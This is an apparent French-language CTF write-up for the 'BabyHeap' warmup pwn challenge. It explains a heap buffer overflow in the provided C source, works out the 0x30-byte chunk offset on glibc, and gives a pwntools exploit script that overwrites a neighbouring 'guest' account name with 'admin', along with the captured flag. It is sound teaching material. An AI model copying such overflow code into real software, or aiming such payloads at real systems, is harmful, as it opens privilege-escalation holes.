# BabyHeap — Warmup (pwn)

- **ID :** 79
- **Catégorie :** warmup
- **Type :** dynamic
- **Service :** `nc warmup-baby-heap.challenges.bsides.shellmates.club 12003`
- **Fichiers fournis :** `dist.zip` (`main.c`, `Dockerfile`, binaire `chall`)
- **Flag :** `shellmates{h34p_chunks_l1v3_n3xt_d00r_t00}`

## 1. Contexte et énoncé

> Write a short bio. Only admin gets the flag.

Le programme alloue un tampon pour une biographie (`bio`), puis un compte
(`acc`) initialisé à `"guest"`. Il lit notre bio, puis affiche le nom du compte
et donne le flag si ce nom vaut `"admin"`. Le code source est fourni.

## 2. Analyse du code

```c
struct account {
    char user[16];
};

static void win(void) {
    char buf[128];
    int fd = open("flag.txt", O_RDONLY);
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n > 0) write(1, buf, n);
    _exit(0);
}

int main(void) {
    ...
    char *bio = malloc(0x20);
    struct account *acc = malloc(sizeof(struct account));
    strcpy(acc->user, "guest");

    printf("Bio: ");
    read(0, bio, 0x100);

    printf("Logged in as: %s\n", acc->user);
    if (strcmp(acc->user, "admin") == 0)
        win();
    puts("Admins only.");
    return 0;
}
```

Le bug est classique : `bio` fait 32 octets (`malloc(0x20)`) mais on lit
`0x100` octets avec `read`. C'est un **heap buffer overflow**.

Les deux allocations sont faites l'une après l'autre sans libération : sur la
pile de l'allocateur (le *heap*), les deux blocs sont contigus. En débordant
`bio`, on atteint donc le contenu de `acc->user`.

### Taille réelle des blocs

Attention à ne pas raisonner uniquement avec la taille demandée à `malloc`.
Sur glibc x86-64 (ici Ubuntu 24.04, glibc 2.39) :

- `malloc(0x20)` réserve un chunk de taille `0x30` (en-tête de 0x10 octets
  compris, avec alignement sur 16 octets) ;
- `malloc(sizeof(struct account))` = `malloc(0x10)` réserve un chunk de taille
  `0x20`.

L'espace utilisateur de `bio` commence à `chunk_bio + 0x10`. Le chunk suivant
(`acc`) commence à `chunk_bio + 0x30`, et son espace utilisateur à
`chunk_bio + 0x40`. Il y a donc **0x30 octets entre `bio` et `acc->user`**.

On peut le vérifier empiriquement en local avec un faux `flag.txt`, en testant
plusieurs offsets :

| Offset avant `"admin"` | Résultat affiché | Interprétation |
|---|---|---|
| `0x20` | `guest` | n'atteint pas `acc` |
| `0x28` | `guest` | n'atteint pas `acc->user` |
| `0x30` | `admin` puis flag | offset correct |
| `0x38` | `AAAAAAAAadmin` | on a écrit au milieu de `acc->user` |

À l'offset `0x30`, on écrase aussi l'en-tête du chunk `acc` (entre `bio` et
`acc->user`) avec des `A`. Ce n'est pas grave ici : après le débordement, le
programme n'appelle plus `malloc`/`free` ; il se contente de lire `acc->user`
avec `strcmp` et `printf`.

![Ghidra — décompilation de main() pour BabyHeap](img/bsides/ghidra-babyheap.png)

*Capture Ghidra : `main()` lit un bio puis vérifie `acc->user` pour appeler `win()`.*

## 3. Exploitation

Payload : `b"A" * 0x30 + b"admin\x00"`.

Le `\x00` final est important : `strcmp` compare des chaînes terminées par un
octet nul. Si l'on envoie un saut de ligne ou plus d'octets après `"admin"`,
la chaîne ne vaut plus exactement `"admin"`.

Script complet dans `challenges/warmup/babyheap/solve.py` :

```python
from pwn import *

p = remote("warmup-baby-heap.challenges.bsides.shellmates.club", 12003)
p.recvuntil(b"Bio: ")
p.send(b"A" * 0x30 + b"admin\x00")
print(p.recvall(timeout=5).decode(errors="replace"))
```

Sortie obtenue :

```text
Logged in as: admin
shellmates{h34p_chunks_l1v3_n3xt_d00r_t00}
```

## 4. Pourquoi ça marche

`read(0, bio, 0x100)` écrit au-delà des 32 octets utiles de `bio` et traverse
l'en-tête du chunk voisin. À l'offset `0x30`, on tombe sur `acc->user`, qui
contenait `"guest"`. On le remplace par `"admin\0"`, puis le programme
affiche `acc->user` et compare `strcmp(acc->user, "admin") == 0` : la condition
est vraie, `win()` affiche le flag.

## 5. Pièges de débutant

- **Utiliser `0x20` comme offset.** `malloc(0x20)` ne signifie pas que le bloc
  suivant commence 0x20 octets plus loin dans l'espace utilisateur : il faut
  compter les métadonnées et l'alignement des chunks.
- **Oublier le terminateur nul après `"admin"`.** Avec un `\n`, on obtient
  `"admin\n"`, et `strcmp` avec `"admin"` échoue.
- **S'inquiéter d'avoir corrompu l'en-tête du chunk.** C'est normal de
  l'écraser en débordant ; il faut simplement vérifier qu'aucune opération
  heap n'a lieu ensuite. Ici, c'est le cas.
- **Croire qu'il faut un `free` ou un pointeur à détourner.** Le challenge
  repose uniquement sur la contiguïté des allocations et sur la comparaison
  qui suit.

## 6. Fichiers produits

- `challenges/warmup/babyheap/solve.py` — exploit testé contre le service distant
- `challenges/warmup/babyheap/chall` — binaire extrait de `dist.zip`
